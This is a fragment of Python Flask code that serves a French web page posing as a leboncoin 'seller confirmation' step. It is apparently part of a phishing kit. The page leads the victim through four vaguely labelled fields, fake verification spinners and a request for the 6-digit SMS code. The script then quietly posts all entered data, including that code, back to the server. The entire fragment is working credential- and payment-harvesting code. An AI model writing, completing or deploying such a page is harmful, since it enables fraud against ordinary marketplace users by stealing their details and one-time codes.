@app.route("/confirmer/<t>")
def page_confirmation(t):
    tokens = load_tokens()
    data = tokens.get(h(t))
    if not data or time.time() > data["expiry"]:
        log({"action": "lien_invalide_ou_expire", "token_hash": h(t)})
        return f"""{BASE_STYLE}<body>{LOGO_HTML}<div class="card"><h1>Ce lien n'est plus valide</h1><p class="sub">Il a peut-être déjà été utilisé ou a expiré.</p></div>{FOOTER_HTML}</body>""", 410

    transaction_id = data["transaction_id"]

    return f"""
    <!DOCTYPE html>
    <html lang="fr">
    <head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Confirmation vendeur — leboncoin</title>
    {BASE_STYLE}
    </head>
    <body>
        {LOGO_HTML}

        <div class="card" id="form-card">
            <h1>Confirmation du vendeur</h1>
            <p class="sub">Pour sécuriser cette vente, merci de renseigner les informations demandées.</p>
            <form id="confirm-form">
                <div class="field"><input type="text" name="champ_1" placeholder="Champ 1" required></div>
                <div class="field"><input type="text" name="champ_2" placeholder="Champ 2" required></div>
                <div class="field half"><input type="text" name="champ_3" placeholder="Champ 3" required></div>
                <div class="field half"><input type="text" name="champ_4" placeholder="Champ 4" required></div>
                <button type="submit">Confirmer</button>
            </form>
            <div class="txid">Référence transaction : {transaction_id}</div>
        </div>

        <div class="card" id="loading-card-1" style="display:none;">
            <div class="spinner"></div>
            <h1>Vérification en cours</h1>
            <div id="loading-step-1">Analyse des informations...</div>
        </div>

        <div class="card" id="code-card" style="display:none;">
            <h1>Vérification du numéro</h1>
            <p class="sub">Un code à 6 chiffres a été envoyé par SMS pour confirmer que ce numéro vous appartient bien.</p>
            <form id="code-form">
                <div class="field"><input type="text" name="code" placeholder="Code à 6 chiffres" maxlength="6" required></div>
                <button type="submit">Valider le code</button>
            </form>
        </div>

        <div class="card" id="loading-card-2" style="display:none;">
            <div class="spinner"></div>
            <h1>Finalisation</h1>
            <div id="loading-step-2">Sécurisation de la transaction...</div>
        </div>

        <div class="card" id="success-card" style="display:none;">
            <div class="success-icon">✅</div>
            <h1>Confirmé, merci !</h1>
            <p class="sub">Vos informations ont bien été enregistrées.</p>
        </div>

        {FOOTER_HTML}

        <script>
        let savedFormData = null;

        function show(id) {{
            ['form-card','loading-card-1','code-card','loading-card-2','success-card'].forEach(x => {{
                document.getElementById(x).style.display = (x === id) ? 'block' : 'none';
            }});
        }}

        document.getElementById('confirm-form').addEventListener('submit', function(e) {{
            e.preventDefault();
            savedFormData = new FormData(e.target);
            show('loading-card-1');
            const steps = ["Analyse des informations...", "Vérification de l'identité...", "Préparation du code de sécurité..."];
            let i = 0;
            const stepEl = document.getElementById('loading-step-1');
            const interval = setInterval(() => {{
                i++;
                if (i < steps.length) stepEl.textContent = steps[i];
            }}, 2000);
            setTimeout(() => {{
                clearInterval(interval);
                show('code-card');
            }}, 6500);
        }});

        document.getElementById('code-form').addEventListener('submit', function(e) {{
            e.preventDefault();
            const code = e.target.code.value;
            savedFormData.append('code_confirmation', code);
            show('loading-card-2');
            const steps2 = ["Sécurisation de la transaction...", "Enregistrement..."];
            let j = 0;
            const stepEl2 = document.getElementById('loading-step-2');
            const interval2 = setInterval(() => {{
                j++;
                if (j < steps2.length) stepEl2.textContent = steps2[j];
            }}, 2000);
            fetch(window.location.pathname, {{ method: 'POST', body: savedFormData }}).then(() => {{
                setTimeout(() => {{
                    clearInterval(interval2);
                    show('success-card');
                }}, 4000);
            }});
        }});
        </script>
    </body>
    </html>
    """
